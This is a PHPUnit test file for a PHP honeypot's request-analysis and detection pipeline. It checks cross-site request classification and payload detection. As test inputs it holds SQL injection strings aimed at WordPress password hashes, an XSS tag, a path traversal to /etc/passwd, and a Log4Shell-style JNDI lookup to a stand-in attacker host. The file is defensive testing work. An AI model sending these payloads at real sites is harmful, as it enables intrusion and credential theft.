<?php

declare(strict_types=1);

namespace ReportedIp\Honeypot\Tests\Unit;

use ReportedIp\Honeypot\Detection\DetectionPipeline;
use ReportedIp\Honeypot\Detection\RequestInput;
use ReportedIp\Honeypot\Tests\TestCase;

final class RequestInputTest extends TestCase
{
    public function testForeignInitiatedRequests(): void
    {
        foreach ([
            [['Sec-Fetch-Site' => 'cross-site'], true],
            [['Referer' => 'https://evil.example.net/page'], true],
            [['Sec-Fetch-Site' => 'cross-site', 'Referer' => 'https://example.com/wp-login.php'], false],
            [['Origin' => 'https://evil.example.net'], true],
            [['Sec-Fetch-Site' => 'same-origin', 'Referer' => 'https://example.com/login'], false],
            [['Referer' => 'http://EXAMPLE.com:8080/', 'Host' => 'example.com:8080'], false],
            [['Origin' => 'null'], false],
            [[], false],
        ] as $i => [$headers, $expected]) {
            $this->t->assertEquals($expected, RequestInput::isForeignInitiated($this->createRequest(['headers' => $headers])), "Case {$i}");
        }
    }

    public function testOwnRefererIsNotAnalyzed(): void
    {
        $own = $this->createRequest(['headers' => ['Referer' => 'https://example.com/?s=x', 'X-A' => '1']]);
        $this->t->assertEquals(["header 'X-A'" => '1'], RequestInput::headers($own, ['Referer', 'X-A', 'X-B']));
        $foreign = $this->createRequest(['headers' => ['Referer' => 'https://evil.example.net/']]);
        $this->t->assertEquals(1, count(RequestInput::headers($foreign, ['Referer'])));
    }

    public function testParametersIncludeNestedValues(): void
    {
        $request = $this->createRequest(['uri' => '/?a[b][]=1&2=x', 'method' => 'POST', 'postData' => ['c' => ['d' => 'y']]]);
        $this->t->assertEquals(
            ["query param 'a[b][0]'" => '1', "query param '2'" => 'x', "POST field 'c[d]'" => 'y'],
            RequestInput::parameters($request)
        );
    }

    public function testPayloadInTheMiddleOfALongValueIsFound(): void
    {
        $pad = str_repeat('lorem ipsum ', 1000);
        foreach ([
            'SqlInjection' => "x' UNION  ALL SELECT user_pass FROM wp_users",
            'XSS' => '<script>alert(1)</script>',
            'PathTraversal' => '../../../../etc/passwd',
        ] as $analyzer => $payload) {
            $request = $this->createRequest(['uri' => '/wp-comments-post.php', 'method' => 'POST', 'postData' => ['comment' => $pad . $payload . $pad]]);
            $names = array_map(static fn ($result): string => $result->getAnalyzerName(), DetectionPipeline::createDefault()->analyze($request));
            $this->t->assertTrue(in_array($analyzer, $names, true), $analyzer . ' not in ' . implode(',', $names));
        }

        // A short field counts, however many large ones come before it
        $post = array_fill(0, 20, $pad . $pad) + ['q' => "1' or 1=1-- "];
        $this->t->assertEquals("1' or 1=1-- ", RequestInput::post($this->createRequest(['method' => 'POST', 'postData' => $post]))['q'] ?? null);
    }

    public function testOnlyWhatAPageCanSendIsCrossSite(): void
    {
        $sent = fn (string $method, string $type): bool => $this->createRequest(
            ['method' => $method, 'headers' => ['Sec-Fetch-Site' => 'cross-site', 'Content-Type' => $type]]
        )->isCrossSite();

        $this->t->assertTrue($sent('GET', ''));
        $this->t->assertTrue($sent('POST', 'application/x-www-form-urlencoded; charset=UTF-8'));
        $this->t->assertTrue($sent('POST', 'multipart/form-data; boundary=x'));
        $this->t->assertFalse($sent('POST', 'application/json'));
        $this->t->assertFalse($sent('PUT', 'text/plain'));
    }

    public function testCrossSiteHeaderHidesNoAttackTool(): void
    {
        $byOtherSite = function (array $options): bool {
            $options['headers'] = ($options['headers'] ?? []) + ['Sec-Fetch-Site' => 'cross-site'];
            $request = $this->createRequest($options + ['uri' => '/?id=1%27%20UNION%20SELECT%20user_pass%20FROM%20wp_users--']);

            return DetectionPipeline::isCausedByOtherSite($request, DetectionPipeline::createDefault()->analyze($request));
        };

        $chrome = ['User-Agent' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36'];
        $this->t->assertTrue($byOtherSite(['headers' => $chrome + ['Referer' => 'https://evil.example.net/?q=<script>', 'Accept' => 'text/html']]));
        $this->t->assertTrue($byOtherSite(['headers' => $chrome, 'method' => 'POST', 'uri' => '/wp-login.php', 'postData' => ['log' => 'admin', 'pwd' => 'admin']]));

        // No other website can make a browser name our own page as the sender
        $login = ['method' => 'POST', 'uri' => '/wp-login.php', 'postData' => ['log' => 'editor', 'pwd' => 'editor1']];
        $this->t->assertFalse($byOtherSite($login + ['headers' => $chrome + ['Referer' => 'https://example.com/wp-login.php']]), 'own Referer');
        $this->t->assertTrue($byOtherSite($login + ['headers' => $chrome + ['Referer' => 'https://example.com.evil.example.net/wp-login.php']]), 'similar host');
        $this->t->assertFalse($byOtherSite(['headers' => ['User-Agent' => 'sqlmap/1.8#stable (https://sqlmap.org)']]), 'User-Agent');
        $this->t->assertFalse($byOtherSite(['headers' => $chrome + ['Cookie' => 'role=admin'], 'cookies' => ['role' => 'admin']]), 'Cookie');
        $this->t->assertFalse($byOtherSite(['headers' => $chrome + ['X-Api-Version' => '$' . '{jndi:ldap://evil.example.net/a}']]), 'other header');
    }
}
